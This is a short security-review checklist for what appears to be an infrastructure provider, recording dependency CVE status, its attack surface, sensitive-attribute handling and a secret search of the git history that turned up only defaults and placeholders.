- [ ] Dependency changes checked for known CVEs — **fails at current versions**; passes after validated upgrade
- [x] Attack surface change assessed — current surface: HTTPS to cluster VIP, SSH 22 to cluster nodes, local file read
- [x] Credential attributes marked `Sensitive` — passes (`provider_sensitive_test.go`), except webhook fields (M-02)
- [x] Secret search of working tree and full git history (143 commits) — no live secrets found; only factory defaults (C-03) and doc placeholders (L-03)
